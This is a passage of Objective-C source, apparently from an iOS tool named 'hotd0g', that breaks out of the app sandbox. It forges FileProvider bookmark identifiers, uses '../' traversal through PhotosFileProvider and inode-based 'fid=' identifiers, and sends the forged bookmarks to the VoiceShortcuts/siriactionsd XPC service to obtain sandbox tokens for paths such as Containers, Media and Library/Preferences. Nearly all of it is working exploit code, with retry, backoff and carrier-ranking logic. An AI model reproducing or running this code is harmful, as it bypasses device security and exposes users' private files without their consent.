    // blobswap's step: bookmark Mobile Documents, let the daemon resolve it, consume the
    // scope, and only then bookmark com~apple~CloudDocs. The CloudDocs bookmark carries a
    // real FileProvider identifier; a synthetic blob resolves to EPERM, which is exactly
    // what a forged identifier fails with when the blob was never valid.
    NSString *documents = @"/private/var/mobile/Library/Mobile Documents";
    NSString *cloudPath = [documents stringByAppendingPathComponent:@"com~apple~CloudDocs"];
    NSError *bootstrapError = nil;
    NSData *bootstrap = [[NSURL fileURLWithPath:documents] bookmarkDataWithOptions:0
                                                includingResourceValuesForKeys:nil
                                                                 relativeToURL:nil
                                                                         error:&bootstrapError];
    if (bootstrap.length && gProxy) {
        NSString *url = nil, *failure = nil;
        NSData *scope = nil;
        if (GXHDResolveLocked(bootstrap, &url, &scope, &failure, 6)) {
            int64_t handle = GXHDConsumeToken(scope);
            GXHLog(@"bootstrap %@ -> %@ handle=%lld", documents, url ?: @"?", (long long)handle);
        } else {
            GXHLog(@"bootstrap resolve failed: %@", failure ?: @"no scope");
        }
    } else {
        GXHLog(@"bootstrap bookmark unavailable: %@", bootstrapError.localizedDescription ?: @"missing");
    }
    NSData *cloudBookmark = [[NSURL fileURLWithPath:cloudPath] bookmarkDataWithOptions:0
                                                includingResourceValuesForKeys:nil
                                                                 relativeToURL:nil
                                                                         error:NULL];
    if (cloudBookmark.length) {
        NSData *record = GXHDRecordFor(cloudBookmark, 0x2070);
        NSArray<NSString *> *parts = record.length
            ? [[[NSString alloc] initWithData:record encoding:NSUTF8StringEncoding] componentsSeparatedByString:@"/"]
            : nil;
        if (parts.count >= 2 && parts[1].length) {
            [candidates addObject:@{@"anchor": cloudPath, @"bookmark": cloudBookmark, @"blob": parts[1],
                                    @"realBlob": @YES}];
            GXHLog(@"carrier candidate: %@ bookmark=%luB blob=real", cloudPath,
                   (unsigned long)cloudBookmark.length);
        }
    }

    for (NSString *anchor in anchors) {
        // The bootstrapped CloudDocs candidate above is the
        // same anchor the anchors list leads with; adding it
        // twice minted a duplicate carrier.
        if ([anchor isEqualToString:cloudPath]
            && candidates.count
            && [candidates.firstObject[@"anchor"]
                isEqualToString:cloudPath]) {
            continue;
        }
        NSError *error = nil;
        NSData *bookmark = [[NSURL fileURLWithPath:anchor] bookmarkDataWithOptions:0
                                                includingResourceValuesForKeys:nil
                                                                 relativeToURL:nil
                                                                         error:&error];
        if (!bookmark.length) continue;
        NSString *blob = GXHDSyntheticBlob;
        NSData *record = GXHDRecordFor(bookmark, 0x2070);
        if (record.length) {
            NSString *identifier = [[NSString alloc] initWithData:record encoding:NSUTF8StringEncoding];
            NSArray<NSString *> *parts = [identifier componentsSeparatedByString:@"/"];
            if (parts.count >= 2 && parts[1].length) blob = parts[1];
        }
        [candidates addObject:@{@"anchor": anchor, @"bookmark": bookmark, @"blob": blob,
                                @"realBlob": @(record.length > 0)}];
        GXHLog(@"carrier candidate: %@ bookmark=%luB blob=%@", anchor, (unsigned long)bookmark.length,
               record.length ? @"real" : @"synthetic");
    }
    gCarrierCandidates = candidates;
    gCarrierState = candidates.count ? 1 : 2;
    if (!candidates.count) GXHLog(@"carrier: no usable anchor bookmark");
    return gCarrierState == 1;
}

#pragma mark - inode lookup for the LocalStorage route

static NSMutableDictionary<NSString *, NSNumber *> *gInodeMap;
static NSMutableDictionary<NSString *, NSNumber *> *gInodeMisses;
static NSTimeInterval gLastSweep;

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

static long GXHDFsGetPath(char *buffer, size_t length, fsid_t fsid, uint64_t object) {
    return syscall(SYS_fsgetpath, buffer, length, &fsid, object);
}

static NSNumber *GXHDInodeForPath(NSString *path) {
    struct stat info;
    if (lstat(path.fileSystemRepresentation, &info) == 0) return @(info.st_ino);

    if (!gInodeMap) gInodeMap = [NSMutableDictionary dictionary];
    if (!gInodeMisses) gInodeMisses = [NSMutableDictionary dictionary];
    if (gInodeMap[path]) return gInodeMap[path];
    if (gInodeMisses[path]) return nil;
    // One sweep per minute is enough while callers probe several unknown paths.
    if (gLastSweep && [NSDate timeIntervalSinceReferenceDate] - gLastSweep < 60) return nil;

    struct statfs volume;
    if (statfs("/private/var", &volume)) return nil;

    NSString *probe = [NSTemporaryDirectory() stringByAppendingPathComponent:NSUUID.UUID.UUIDString];
    int descriptor = open(probe.fileSystemRepresentation, O_CREAT | O_EXCL | O_WRONLY | O_NOFOLLOW | O_CLOEXEC, 0600);
    struct stat own;
    uint64_t upper = 0;
    if (descriptor >= 0) {
        if (fstat(descriptor, &own) == 0) upper = (uint64_t)own.st_ino + 1200000;
        close(descriptor);
        unlink(probe.fileSystemRepresentation);
    }
    if (!upper) upper = 1500000;

    gLastSweep = [NSDate timeIntervalSinceReferenceDate];
    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:6];
    char buffer[4096];
    BOOL completed = YES;
    BOOL callerAborted = NO;
    for (uint64_t inode = 1; inode <= upper; inode++) {
        @autoreleasepool {
            if (!(inode % 4096) &&
                (deadline.timeIntervalSinceNow < 0 || OSMSystemAccessDeadlineExceeded())) {
                completed = NO;
                callerAborted = OSMSystemAccessDeadlineExceeded();
                break;
            }
            if (GXHDFsGetPath(buffer, sizeof(buffer), volume.f_fsid, inode) <= 0) continue;
            NSString *name = [NSString stringWithUTF8String:buffer];
            if (!name.length) continue;
            gInodeMap[name] = @(inode);
            if ([name hasPrefix:@"/private"]) {
                gInodeMap[[@"/var" stringByAppendingString:[name substringFromIndex:8]]] = @(inode);
            }
        }
    }
    NSNumber *found = gInodeMap[path];
    // Only a completed sweep proves the path has no inode. Recording
    // a miss for an aborted sweep would block the path until reset
    // even though its inode may sit past the abort point.
    if (!found && completed) gInodeMisses[path] = @YES;
    // A caller-deadline abort proves nothing about sweep cost either:
    // don't consume the 60s throttle, the next caller (fresh
    // deadline) may finish the sweep. The sweep's own 6s cap keeps
    // the throttle, since an immediate retry would abort again.
    if (callerAborted) gLastSweep = 0;
    GXHLog(@"inode lookup for %@: %@ (%lu paths cached)", path, found ?: @"miss", (unsigned long)gInodeMap.count);
    return found;
}

#pragma mark - public entry points

@implementation GXHotd0gAccess

+ (NSString *)backendTag { return GXHDBuildTag; }

+ (BOOL)supported {
#if TARGET_OS_SIMULATOR
    return NO;
#else
    NSOperatingSystemVersion version = NSProcessInfo.processInfo.operatingSystemVersion;
    return version.majorVersion >= 15 && version.majorVersion <= 27;
#endif
}

+ (BOOL)available {
    if (![self supported]) return NO;
    NSLock *lock = GXHDLock();
    [lock lock];
    // A connection counts as available until a call proves otherwise; NSXPC delivers
    // the daemon's rejection asynchronously, so there is nothing to probe here.
    BOOL ready = GXHDConnectStrategyLocked(gStrategyInUse >= 0 ? gStrategyInUse : 0);
    [lock unlock];
    return ready;
}

+ (void)reset {
    NSLock *lock = GXHDLock();
    [lock lock];
    [gConnection invalidate];
    gConnection = nil;
    gProxy = nil;
    gConnectionState = 0;
    gConnectionError = nil;
    gCarrierState = 0;
    gCarrierCandidates = nil;
    gCarrierScores = nil;
    gCarrierGeneration++;
    gInodeMap = nil;
    gInodeMisses = nil;
    gLastGrant = nil;
    gStrategyInUse = -1;
    gNextRetry = nil;
    atomic_store(&gInterrupted, false);
    [lock unlock];
}

+ (void)resetPreservingBackoffArmedAfter:(NSDate *)snapshot {
    NSLock *lock = GXHDLock();
    [lock lock];
    // Keep a backoff armed after the snapshot (new route already
    // hit the daemon); clear only the pre-existing one.
    NSDate *keep = (gNextRetry != snapshot) ? gNextRetry : nil;
    [gConnection invalidate];
    gConnection = nil;
    gProxy = nil;
    gConnectionState = 0;
    gConnectionError = nil;
    gCarrierState = 0;
    gCarrierCandidates = nil;
    gCarrierScores = nil;
    gCarrierGeneration++;
    gInodeMap = nil;
    gInodeMisses = nil;
    gLastGrant = nil;
    gStrategyInUse = -1;
    gNextRetry = keep;
    atomic_store(&gInterrupted, false);
    [lock unlock];
}

+ (NSDate *)retryBackoffDeadline {
    NSLock *lock = GXHDLock();
    [lock lock];
    NSDate *deadline = gNextRetry;
    [lock unlock];
    return deadline;
}

+ (BOOL)clearRetryBackoffArmedSince:(NSDate *)previous {
    NSLock *lock = GXHDLock();
    [lock lock];
    // Identity, not equality: the same NSDate object means the leaf
    // attempt never re-armed the backoff. If that object is still in
    // the future, the leaf was rejected BY the pre-existing backoff
    // and the ancestor must respect it too. A different object was
    // armed by the leaf attempt itself; clearing it is the whole
    // point of the ancestor fallback. Same-but-expired/nil blocks
    // nothing (leaf failed for another reason, e.g. no inode).
    if (gNextRetry == previous) {
        BOOL inForce = gNextRetry && [gNextRetry timeIntervalSinceNow] > 0;
        [lock unlock];
        return !inForce;
    }
    gNextRetry = nil;
    [lock unlock];
    return YES;
}

+ (NSString *)plannedRouteForPath:(NSString *)path {
    NSString *canonical = GXHDNormalizedPath(path);
    // Exact Containers parent too (0.3.7 audit A1): the cleaner
    // holds the parent grant; without the exact match it fell to
    // the LocalStorage fid scan and a -5 armed the global backoff.
    if ([canonical isEqualToString:@"/private/var/mobile/Containers"] ||
        [canonical hasPrefix:@"/private/var/mobile/Containers/"]) return @"photos";
    if ([canonical isEqualToString:@"/private/var/mobile/Media"] ||
        [canonical hasPrefix:@"/private/var/mobile/Media/"]) return @"photos";
    if (canonical.length) return @"fid";
    return @"none";
}

+ (int64_t)acquirePath:(NSString *)path {
    return [self acquirePath:path route:nil detail:nil];
}

+ (int64_t)acquirePath:(NSString *)path
                 route:(NSString **)route
                detail:(NSDictionary<NSString *, id> **)detail {
    if (route) *route = @"none";
    static dispatch_once_t startOnce;
    dispatch_once(&startOnce, ^{ GXHLog(@"backend %@ · acquire start", GXHDBuildTag); });
    if (![self supported]) return GXHotd0gErrorUnsupported;

    NSString *canonical = GXHDNormalizedPath(path);
    if (!canonical.length) return GXHotd0gErrorOutside;

    NSString *provider = nil;
    NSString *item = nil;
    NSString *routeName = nil;
    // Ordered provider attempts. Library targets additionally try the
    // PhotosFileProvider traversal (same shape as the Media route) after
    // the LocalStorage fid route, which resolves Preferences file targets
    // back to the carrier instead of granting them.
    NSMutableArray<NSDictionary *> *attempts = [NSMutableArray array];
    if ([canonical isEqualToString:@"/private/var/mobile/Containers"] ||
        [canonical hasPrefix:@"/private/var/mobile/Containers/"]) {
        // PhotosFileProvider sits four levels under Containers.
        // The exact parent uses the Media shape (five ups + name);
        // the resolved-canonical check below still requires an
        // exact match before any scope is handed back.
        provider = @"com.apple.mobileslideshow.PhotosFileProvider";
        item = [canonical isEqualToString:@"/private/var/mobile/Containers"]
            ? @"../../../../../Containers"
            : [@"../../../../" stringByAppendingString:
                [canonical substringFromIndex:[@"/private/var/mobile/Containers/" length]]];
        routeName = @"photos";
    } else if ([canonical isEqualToString:@"/private/var/mobile/Media"] ||
               [canonical hasPrefix:@"/private/var/mobile/Media/"]) {
        provider = @"com.apple.mobileslideshow.PhotosFileProvider";
        item = @"../../../../../Media";
        if (canonical.length > [@"/private/var/mobile/Media" length]) {
            item = [item stringByAppendingString:[canonical substringFromIndex:[@"/private/var/mobile/Media" length]]];
        }
        routeName = @"photos";
    } else {
        // LocalStorage resolves `fid=<inode>`; the inode is the only name we need.
        provider = @"com.apple.FileProvider.LocalStorage";
        NSNumber *inode = GXHDInodeForPath(canonical);
        if (!inode) return GXHotd0gErrorNoInode;
        item = [NSString stringWithFormat:@"fid=%@", inode];
        routeName = @"fid";
    }
    [attempts addObject:@{@"provider": provider, @"item": item, @"route": routeName}];
    if ([canonical hasPrefix:@"/private/var/mobile/Library/"]) {
        NSString *libraryItem = [@"../../../../../Library" stringByAppendingString:
            [canonical substringFromIndex:[@"/private/var/mobile/Library" length]]];
        [attempts addObject:@{@"provider": @"com.apple.mobileslideshow.PhotosFileProvider",
                              @"item": libraryItem, @"route": @"photos"}];
    }
    if (route) *route = routeName;

    NSLock *lock = GXHDLock();
    [lock lock];
    if (gNextRetry && [gNextRetry timeIntervalSinceNow] > 0) {
        // 0.3.8: backoff short-circuit must not impersonate a
        // daemon that did not answer. Distinct code, one log
        // line, daemon untouched.
        GXHLog(@"backoff in force for %@ (daemon not contacted)", canonical);
        [lock unlock];
        return GXHotd0gErrorBackoff;
    }
    if (!GXHDCarriersLocked()) {
        [lock unlock];
        return GXHotd0gErrorCarrier;
    }
    NSUInteger carrierGeneration = gCarrierGeneration;

    static dispatch_once_t transportOnce;
    dispatch_once(&transportOnce, ^{
        // Control service: if this one answers, the xpc pipeline itself is fine and a
        // refusal on VoiceShortcuts is the service's decision, not our bug.
        NSString *control = GXHDRawPing(@"com.apple.system.logger");
        GXHLog(@"raw ping com.apple.system.logger: %@", control);
        NSString *ping = GXHDRawPing(@"com.apple.siri.VoiceShortcuts.xpc");
        GXHLog(@"raw ping VoiceShortcuts: %@", ping);
        GXHLog(@"client privileges: %@", GXHDClientPrivileges());
        GXHLog(@"%@", GXHDShortcutsInstalled());
        gServiceReachable = [ping hasPrefix:@"reply:"];
        GXHLog(@"siriactionsd reachable at transport level: %d", gServiceReachable);
    });

    NSString *url = nil;
    NSString *failure = nil;
    NSString *carrierUsed = nil;
    NSData *scope = nil;
    // Initial code is Connect, never Refused: a scan that
    // never reached the daemon must not fabricate a refusal
    // (Gemini R1 P1-4). Refusal stop is strategy-scoped below;
    int64_t failureCode = GXHotd0gErrorConnect;
    BOOL sawRefused = NO;
    BOOL transientStopAttempts = NO;
    NSInteger previousStrategy = gStrategyInUse;
    NSInteger start = previousStrategy >= 0 ? previousStrategy : 0;
    for (NSDictionary *attempt in attempts) {
    provider = attempt[@"provider"];
    item = attempt[@"item"];
    routeName = attempt[@"route"];
    if (route) *route = routeName;
    // A service that kills even a bare message will not care about arity or options;
    // stop after two strategies instead of burning twenty seconds on eight.
    NSInteger strategyCount = gServiceReachable ? 8 : 2;
    BOOL refusedStop = NO;
    for (NSInteger n = 0; n < strategyCount && !scope.length && !refusedStop; n++) {
        // 0.3.8 audit: -5 stops the strategy scan only after
        // EVERY carrier under this strategy was refused or
        // discarded; refusal can be carrier-specific.
        BOOL strategyAllRefused = gCarrierCandidates.count > 0;
        BOOL strategySawRefused = NO;
        if (OSMSystemAccessDeadlineExceeded()) break;
        NSInteger strategy = (start + n) % 8;
        atomic_store(&gInterrupted, false);
        if (!GXHDConnectStrategyLocked(strategy)) {
            failureCode = GXHotd0gErrorConnect;
            continue;
        }
        for (NSDictionary *candidate in GXHDOrderedCarriersLocked(provider)) {
            if (OSMSystemAccessDeadlineExceeded()) break;
            // The Photos traversal and LocalStorage both want an empty domain:
            // fp:/<blob>/<provider>//<item> (the empty component still needs its slash).
            NSString *identifier = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@",
                                    candidate[@"blob"], provider, @"", item];
            NSString *rewriteError = nil;
            NSData *forged = GXHDRewriteKey(candidate[@"bookmark"], 0x2070,
                                            [identifier dataUsingEncoding:NSUTF8StringEncoding], &rewriteError);
            if (!forged) {
                GXHLog(@"forge failed on %@: %@", candidate[@"anchor"], rewriteError);
                failureCode = GXHotd0gErrorForge;
                strategyAllRefused = NO;
                continue;
            }
            GXHLog(@"resolve %@ via %@ (item=%@, fpid=%@, carrier=%@, strategy=%ld)",
                   canonical, provider, item, identifier, candidate[@"anchor"], (long)strategy);
            NSData *candidateScope = nil;
            NSString *candidateURL = nil;
            NSString *candidateFailure = nil;
            atomic_store(&gInterrupted, false);
            BOOL resolved = GXHDResolveLocked(forged, &candidateURL, &candidateScope, &candidateFailure, 2.5);
            if (!resolved && !candidateScope.length) {
                GXHLog(@"strategy %ld carrier %@: %@", (long)strategy, candidate[@"anchor"],
                       candidateFailure ?: @"no scope token");
                failure = candidateFailure;
                // Interruption first: a dropped XPC connection
                // also surfaces as a resolve timeout (reply
                // block dropped), and that shape must advance
                // to the next strategy, not stop as -6.
                if (atomic_load(&gInterrupted)) {
                    failureCode = GXHotd0gErrorConnect;
                    strategyAllRefused = NO;
                    break;
                }
                BOOL timedOut = [candidateFailure hasPrefix:@"no reply within"];
                if (timedOut) {
                    // 0.3.8 audit: a hung daemon is transient
                    // (-6), never a hard refusal. Stop this
                    // provider and arm backoff below.
                    failureCode = GXHotd0gErrorTimeout;
                    refusedStop = YES;
                    transientStopAttempts = YES;
                    break;
                }
                // Local failures (no proxy / KVC / invoke) are
                // interface/arity-shaped, not daemon refusals:
                // they must not trigger refusedStop, scanning
                // other strategies is the whole point (audit).
                if ([candidateFailure hasPrefix:@"no proxy"] ||
                    [candidateFailure hasPrefix:@"KVC on wrapper"] ||
                    [candidateFailure hasPrefix:@"invoke failed"]) {
                    failureCode = GXHotd0gErrorForge;
                    strategyAllRefused = NO;
                    continue;
                }
                failureCode = GXHotd0gErrorRefused;
                // Daemon answered and refused this carrier;
                // remaining carriers may still succeed.
                // Demote it for this provider so the next
                // acquire tries a proven carrier first.
                GXHDRecordCarrierOutcomeLocked(
                    provider, candidate[@"anchor"],
                    GXCarrierOutcomeRefused);
                sawRefused = YES;
                strategySawRefused = YES;
                continue;
            }
            // A token that resolved somewhere else (observed for
            // Library/Preferences file targets, which LocalStorage resolves
            // back to the carrier's own container) must not poison the whole
            // acquisition: skip this candidate and keep trying the remaining
            // carriers/strategies instead of discarding after the loop.
            NSString *candidateCanonical = GXHDNormalizedPath([candidateURL stringByStandardizingPath]);
            if (![candidateCanonical isEqualToString:canonical]) {
                GXHLog(@"discard-continue %@: token resolved to %@ (expected %@), trying next candidate",
                       canonical, candidateCanonical.length ? candidateCanonical : @"?", canonical);
                failure = [NSString stringWithFormat:@"token resolved to %@",
                           candidateCanonical.length ? candidateCanonical : @"?"];
                failureCode = GXHotd0gErrorRefused;
                // Discard is NOT success (token resolved to
                // the carrier itself, e.g. .GlobalPreferences
                // via Caches): neutral score, never promoted.
                GXHDRecordCarrierOutcomeLocked(
                    provider, candidate[@"anchor"],
                    GXCarrierOutcomeDiscarded);
                sawRefused = YES;
                strategySawRefused = YES;
                continue;
            }
            scope = candidateScope;
            url = candidateURL;
            carrierUsed = candidate[@"anchor"];
            break;
        }
        if (!scope.length && strategyAllRefused && strategySawRefused) {
            // Every carrier refused/discarded under this
            // strategy: scanning remaining strategies only
            // risks overwriting -5 with -2 (0.3.8).
            refusedStop = YES;
        }
        if (!scope.length && atomic_load(&gInterrupted)) continue;   // daemon closed us: next strategy
    }
    if (scope.length) break;
    if (transientStopAttempts) break;
    // This provider produced no usable scope; reset the retry backoff so
    // the next provider attempt is not blocked by it, then try it.
    gNextRetry = nil;
    }
    if (!scope.length) {
        if (OSMSystemAccessDeadlineExceeded()) {
            // Caller deadline aborted the attempt; the daemon was not
            // proven refusing. Do not poison the next 60s with backoff,
            // and report a transient connect failure, not refused.
            // Deadline reports Connect (-2): drop the
            // connection unconditionally, a resolve may be
            // stuck on it; restore the pre-scan label (-1
            // stays -1, never polluted to 0).
            [gConnection invalidate];
            gConnection = nil;
            gProxy = nil;
            gConnectionState = 0;
            gStrategyInUse = previousStrategy;
            [lock unlock];
            GXHLog(@"deadline aborted acquire for %@", canonical);
            return GXHotd0gErrorConnect;
        }
        // 0.3.8: a hard refusal (-5) is the daemon answering;
        // it must neither arm the global 60s backoff (one
        // refused target poisoned every container acquire on
        // device) nor be overwritten by a later -2. Backoff
        // arms only on a genuine connect failure. Restore the
        // strategy label so a failed scan does not pin the
        // next acquire to a strategy that never succeeded.
        // Refusal wins over a later Connect: the daemon
        // answered, so no backoff may arm (Gemini R1 P0-1).
        // Only a genuine Timeout outranks refusal (hung
        // daemon: arm backoff below).
        if (sawRefused && failureCode != GXHotd0gErrorTimeout) {
            failureCode = GXHotd0gErrorRefused;
        }
        if (failureCode == GXHotd0gErrorConnect ||
            failureCode == GXHotd0gErrorTimeout) {
            gNextRetry = [NSDate dateWithTimeIntervalSinceNow:60];
        }
        // Restore the pre-scan label (-1 stays -1) AND drop
        // the connection when it mismatches that label or
        // the failure is transient (-2/-6): a same-strategy
        // timeout otherwise keeps a stuck connection pinned
        // forever (Gemini R1 P2-5).
        if (gStrategyInUse != previousStrategy ||
            failureCode == GXHotd0gErrorConnect ||
            failureCode == GXHotd0gErrorTimeout) {
            [gConnection invalidate];
            gConnection = nil;
            gProxy = nil;
            gConnectionState = 0;
        }
        gStrategyInUse = previousStrategy;
        [lock unlock];
        GXHLog(@"no scope for %@ after every strategy (%@)", canonical, failure ?: @"no reply");
        if (gMethodTypes.length) GXHLog(@"daemon protocol types: %@", gMethodTypes);
        return failureCode;
    }

    NSString *tokenClass = GXHDTokenClass(scope);
    int64_t handle = GXHDConsumeToken(scope);
    [lock unlock];

    NSString *resolvedCanonical = GXHDNormalizedPath([url stringByStandardizingPath]);
    BOOL matches = [resolvedCanonical isEqualToString:canonical];
    BOOL reachable = access(canonical.fileSystemRepresentation, F_OK) == 0;
    BOOL readable = access(canonical.fileSystemRepresentation, R_OK) == 0;
    BOOL writable = access(canonical.fileSystemRepresentation, W_OK) == 0;
    // A token that resolved elsewhere is worse than no token. Even if the requested
    // path happens to be reachable (for example read-only SystemGroup metadata), the
    // scope must never be handed back as if it covered the target.
    BOOL discarded = NO;
    if (handle >= 0 && !matches) {
        GXHLog(@"discard %@: token resolved to %@ (expected %@)",
               canonical, resolvedCanonical.length ? resolvedCanonical : @"?", canonical);
        if (GXHDRelease) GXHDRelease(handle);
        handle = GXHotd0gErrorRefused;
        discarded = YES;
    }
    GXHLog(@"grant %@ token=%@ handle=%lld resolved=%@ reachable=%d r=%d w=%d",
           canonical, tokenClass, (long long)handle,
           resolvedCanonical.length ? resolvedCanonical : @"?", reachable, readable, writable);

    NSDictionary *snapshot = @{@"path": canonical, @"route": routeName, @"provider": provider,
                               @"item": item, @"carrier": carrierUsed ?: @"",
                               @"failure": failure ?: @"", @"tokenClass": tokenClass, @"handle": @(handle),
                               @"resolved": resolvedCanonical ?: @"", @"readable": @(readable),
                               @"writable": @(writable), @"reachable": @(reachable),
                               @"matches": @(matches)};
    // One lock for score + last-grant writeback: two
    // separate lockings let a reset land between them and
    // resurrect the old route's score into the cleared
    // table. The generation check also drops the writeback
    // when a reset and a fresh carrier rebuild both landed
    // while this acquire was consuming (state is ready
    // again, but it is a different table; gate stage 4).
    NSLock *writeLock = GXHDLock();
    [writeLock lock];
    if (gCarrierState == 1
        && gCarrierGeneration == carrierGeneration) {
        if (handle >= 0 && matches) {
            GXHDRecordCarrierOutcomeLocked(
                provider, carrierUsed, GXCarrierOutcomeSuccess);
        }
        gLastGrant = [NSMutableDictionary dictionaryWithDictionary:snapshot];
    }
    [writeLock unlock];

    if (detail) *detail = snapshot;
    if (handle < 0) return discarded ? GXHotd0gErrorRefused : GXHotd0gErrorConsume;
    return handle;
}

+ (BOOL)hasProbedStrategy {
    NSLock *lock = GXHDLock();
    [lock lock];
    BOOL probed = gStrategyInUse >= 0;
    [lock unlock];
    return probed;
}

+ (int64_t)acquireDirectBookmarkPath:(NSString *)path {
    return [self acquireDirectBookmarkPath:path
            armBackoffOnTransientFailure:NO];
}

+ (int64_t)acquireDirectBookmarkPath:(NSString *)path
    armBackoffOnTransientFailure:(BOOL)armBackoff {
    if (![self supported]) return GXHotd0gErrorUnsupported;
    if (OSMSystemAccessDeadlineExceeded()) return GXHotd0gErrorConnect;
    NSString *canonical = GXHDNormalizedPath([path stringByStandardizingPath]);
    if (!canonical.length) return GXHotd0gErrorOutside;
    NSError *bookmarkError = nil;
    NSData *bookmark = [[NSURL fileURLWithPath:canonical] bookmarkDataWithOptions:0
                                           includingResourceValuesForKeys:nil
                                                            relativeToURL:nil error:&bookmarkError];
    if (!bookmark.length) {
        GXHLog(@"direct bookmark unavailable for %@: %@", canonical,
               bookmarkError.localizedDescription ?: @"missing");
        return GXHotd0gErrorCarrier;
    }
    NSLock *lock = GXHDLock();
    [lock lock];
    @try {
        if (gNextRetry && [gNextRetry timeIntervalSinceNow] > 0) {
            GXHLog(@"backoff in force for %@ (direct, daemon not contacted)", canonical);
            return GXHotd0gErrorBackoff;
        }
        // Gemini R2 P1-1: a cold-start direct attempt
        // connects strategy 0, which writes gStrategyInUse
        // = 0 and breaks hasProbedStrategy (the bridge
        // then skips the full strategy scan) even when
        // this attempt fails. Save the label; every
        // failure exit on an unknown strategy destroys
        // the connection and restores it (-1 stays -1).
        NSInteger previousStrategy = gStrategyInUse;
        BOOL knownStrategy = previousStrategy >= 0;
        void (^invalidateConnection)(void) = ^{
            [gConnection invalidate];
            gConnection = nil;
            gProxy = nil;
            gConnectionState = 0;
        };
        void (^restoreUnknownStrategy)(void) = ^{
            if (!knownStrategy) {
                invalidateConnection();
                gStrategyInUse = previousStrategy;
            }
        };
        if (!gProxy) {
            NSInteger strategy = knownStrategy ? gStrategyInUse : 0;
            if (!GXHDConnectStrategyLocked(strategy)) {
                GXHLog(@"direct bookmark connect failed for %@", canonical);
                // Gemini R2 P1-2: caller deadline first —
                // no backoff arming, no refusal verdict,
                // stuck connection dropped, label restored.
                if (OSMSystemAccessDeadlineExceeded()) {
                    invalidateConnection();
                    gStrategyInUse = previousStrategy;
                    return GXHotd0gErrorConnect;
                }
                if (armBackoff && knownStrategy) {
                    gNextRetry = [NSDate dateWithTimeIntervalSinceNow:60];
                }
                restoreUnknownStrategy();
                return GXHotd0gErrorConnect;
            }
        }
        NSString *url = nil;
        NSString *failure = nil;
        NSData *scope = nil;
        atomic_store(&gInterrupted, false);
        BOOL resolved = GXHDResolveLocked(bookmark, &url, &scope, &failure, 6);
        if (!resolved && !scope.length) {
            GXHLog(@"direct bookmark resolve failed for %@: %@", canonical, failure ?: @"no scope token");
            // Gemini R2 P1-2: deadline before every other
            // classification — a deadline abort must not
            // arm the 60s backoff, and a non-no-reply
            // failure text under deadline is Connect,
            // never a fabricated -5 refusal.
            if (OSMSystemAccessDeadlineExceeded()) {
                invalidateConnection();
                gStrategyInUse = previousStrategy;
                return GXHotd0gErrorConnect;
            }
            // Backoff arming is opt-in: the MobileGestalt
            // caller falls back to acquirePath, which owns
            // arming there (arming here broke that fallback).
            // The Containers-parent caller early-returns on
            // transient failure instead, so it opts in: a
            // known-strategy -2/-6 arms normally
            // (Gemini R1 P1-3/P2-5). Dropping the stuck
            // connection is NOT opt-in (Gemini R2 P1-1):
            // interrupted/no-reply invalidates
            // unconditionally, only gNextRetry stays
            // inside armBackoff && knownStrategy.
            if (atomic_load(&gInterrupted)) {
                if (armBackoff && knownStrategy) {
                    gNextRetry = [NSDate dateWithTimeIntervalSinceNow:60];
                }
                invalidateConnection();
                if (!knownStrategy) gStrategyInUse = previousStrategy;
                return GXHotd0gErrorConnect;
            }
            if ([failure hasPrefix:@"no reply within"]) {
                if (armBackoff && knownStrategy) {
                    gNextRetry = [NSDate dateWithTimeIntervalSinceNow:60];
                }
                invalidateConnection();
                if (!knownStrategy) gStrategyInUse = previousStrategy;
                return GXHotd0gErrorTimeout;
            }
            if ([failure hasPrefix:@"no proxy"] ||
                [failure hasPrefix:@"KVC on wrapper"] ||
                [failure hasPrefix:@"invoke failed"]) {
                restoreUnknownStrategy();
                return GXHotd0gErrorForge;
            }
            restoreUnknownStrategy();
            return GXHotd0gErrorRefused;
        }
        gNextRetry = nil;
        int64_t handle = GXHDConsumeToken(scope);
        NSString *resolvedCanonical = GXHDNormalizedPath([url stringByStandardizingPath]);
        BOOL matches = [resolvedCanonical isEqualToString:canonical];
        GXHLog(@"direct bookmark %@ token=%@ handle=%lld resolved=%@ matches=%d",
               canonical, GXHDTokenClass(scope), (long long)handle,
               resolvedCanonical.length ? resolvedCanonical : @"?", matches);
        if (handle >= 0 && !matches) {
            GXHLog(@"discard direct bookmark token for %@: resolved to %@", canonical, resolvedCanonical ?: @"?");
            if (GXHDRelease) GXHDRelease(handle);
            restoreUnknownStrategy();
            return GXHotd0gErrorRefused;
        }
        if (handle < 0) {
            restoreUnknownStrategy();
            return GXHotd0gErrorConsume;
        }
        return handle;
    } @finally {
        [lock unlock];
    }
}

+ (NSArray<NSString *> *)orderedCarrierAnchors:(NSArray<NSString *> *)anchors
                                        scores:(NSDictionary<NSString *, NSNumber *> *)scores {
    // Stable insertion by score: equal scores keep the
    // original preference order.
    NSMutableArray<NSString *> *ordered = [NSMutableArray array];
    for (NSString *anchor in anchors) {
        NSInteger score = scores[anchor].integerValue;
        NSUInteger index = ordered.count;
        for (NSUInteger i = 0; i < ordered.count; i++) {
            if (scores[ordered[i]].integerValue < score) {
                index = i;
                break;
            }
        }
        [ordered insertObject:anchor atIndex:index];
    }
    return ordered;
}

+ (NSInteger)updatedCarrierScore:(NSInteger)score afterOutcome:(GXCarrierOutcome)outcome {
    switch (outcome) {
        case GXCarrierOutcomeSuccess: return MIN(score + 3, 30);
        case GXCarrierOutcomeRefused: return MAX(score - 2, -30);
        case GXCarrierOutcomeDiscarded:
        case GXCarrierOutcomeTransient:
            return score;
    }
}

+ (NSDictionary<NSString *, id> *)diagnostics {
    NSLock *lock = GXHDLock();
    [lock lock];
    NSDictionary *state = @{
        @"supported": @([self supported]),
        @"connected": @(gConnectionState == 1),
        @"connectionError": gConnectionError ?: @"",
        @"machProbe": gProbeText ?: @"",
        @"realProtocol": @(gRealProtocol),
        @"completionArity": @(gCompletionArity),
        @"carrier": @(gCarrierState == 1),
        @"carrierAnchors": @(gCarrierCandidates.count),
        // Copies: the live mutable dictionaries are mutated
        // in place under the lock by later acquires, and a
        // caller enumerating the returned state after unlock
        // would race that mutation.
        @"carrierScores": gCarrierScores
            ? [gCarrierScores copy] : @{},
        @"realBlobCarrier": @([gCarrierCandidates.firstObject[@"realBlob"] boolValue]),
        @"lastGrant": gLastGrant ? [gLastGrant copy] : @{},
    };
    [lock unlock];
    return state;
}

+ (NSString *)descriptionForError:(int64_t)code {
    switch (code) {
        case GXHotd0gErrorUnsupported: return @"hotd0g is unavailable on this build";
